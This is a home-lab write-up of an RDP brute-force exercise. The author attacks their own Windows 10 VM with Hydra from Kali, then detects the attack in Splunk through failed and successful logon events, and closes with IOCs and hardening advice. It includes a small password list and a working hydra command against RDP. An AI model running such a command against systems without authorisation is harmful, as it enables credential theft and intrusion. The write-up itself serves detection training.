# Exercise 1: RDP Brute Force

## Summary

I ran a brute-force attack from Kali against a Windows 10 target's RDP service, then detected and investigated it using Splunk, fed by Sysmon and Windows Security logs via a Universal Forwarder. This simulates a common real-world attack: an exposed RDP service hit with an automated password-guessing tool.

**MITRE ATT&CK mapping:** T1110 — Brute Force (Credential Access)

## Environment

| Machine | Role | IP |
|---|---|---|
| Kali Linux | Attacker | 192.168.51.3 |
| Windows 10 Pro (VM) | Target | 192.168.51.10 |
| Host laptop | SIEM (Splunk) | 192.168.51.1 |

Target account: `attacktest` (local account, added to the "Remote Desktop Users" group to allow RDP logon).

## Attack

A small wordlist was built containing common passwords plus the account's real password, to simulate a realistic dictionary attack:

```
123456
password
admin123
Test@123
qwerty
```

Attack launched with Hydra:

```
hydra -l attacktest -P /home/kali/passwords.txt rdp://192.168.51.10
```

**Result:**

```
[3389][rdp] host: 192.168.51.10   login: attacktest   password: Test@123
1 of 1 target successfully completed, 1 valid password found
```

![Hydra attack result](screenshots/02-hydra-attack-success.png)

## Detection

Windows Security logs showed the expected pattern: a burst of failed logons (Event ID 4625) immediately followed by one successful logon (Event ID 4624), same account, within a 2-second window.

**Search used:**

```
index=windows (EventCode=4624 OR EventCode=4625) Account_Name=attacktest
```

![Raw Splunk events](screenshots/03-splunk-raw-events.png)

Expanding the individual events confirmed the key IOCs:
- **Source IP:** 192.168.51.3 (Kali) on both the failed and successful logons
- **Logon Type:** 10 (RemoteInteractive / RDP) on the successful 4624
- **Account targeted:** `attacktest`

![Expanded 4625 event](screenshots/04-expanded-4625.png)
![Expanded 4624 event](screenshots/05-expanded-4624.png)

## Detection logic

To turn this from a one-off observation into something a SOC could actually alert on, I built a search that flags any account with multiple failed logons in a short window:

```
index=windows EventCode=4625 Account_Name=attacktest
| stats count as failed_attempts, min(_time) as first_attempt, max(_time) as last_attempt by Account_Name
| where failed_attempts >= 2
| convert ctime(first_attempt) ctime(last_attempt)
```

**Result:** `attacktest` showed 6 failed attempts between 21:13:47 and 21:13:49 — a 2-second burst, consistent with automated password guessing rather than a human mistyping a password.

![Detection search result](screenshots/06-detection-search.png)

In a production environment, this logic would be saved as a scheduled alert, with the threshold and time window tuned to the organization's baseline (to reduce false positives from legitimate users who occasionally mistype a password).

## Indicators of Compromise (IOCs)

| Type | Value |
|---|---|
| Source IP | 192.168.51.3 |
| Target account | attacktest |
| Technique | RDP brute force (dictionary attack) |
| Logon Type | 10 (RDP) |
| Event IDs | 4625 (failed), 4624 (success) |

## Recommendation

- Enforce account lockout after a small number of failed attempts.
- Require MFA for RDP access, or disable direct RDP exposure and require VPN access instead.
- Alert on any account with 3+ failed logons within a short window, especially when followed by a success from the same source.
- Restrict "Remote Desktop Users" group membership to only accounts that genuinely need it.

## Challenges faced (and fixed)

Building this exercise surfaced several real networking and Windows configuration issues, each of which had to be diagnosed and resolved independently:

- **Host-only network adapter not getting an IP on Kali** — fixed by creating a static NetworkManager connection profile instead of relying on DHCP, which kept failing silently after VM reboots.
- **RDP port not listening despite the service showing "Running"** — resolved with a full VM reboot after registry/firewall changes, which cleared a stale binding.
- **NLA/certificate negotiation failures** between Kali's RDP client and Windows — understood and worked around using the correct connection flags.
- **Account authenticating but being rejected** — the target account wasn't a member of the "Remote Desktop Users" group, which silently blocks RDP logon even with correct credentials.

Each of these mirrors a real troubleshooting scenario an analyst or engineer would face when standing up or securing infrastructure — not just reading logs after the fact.
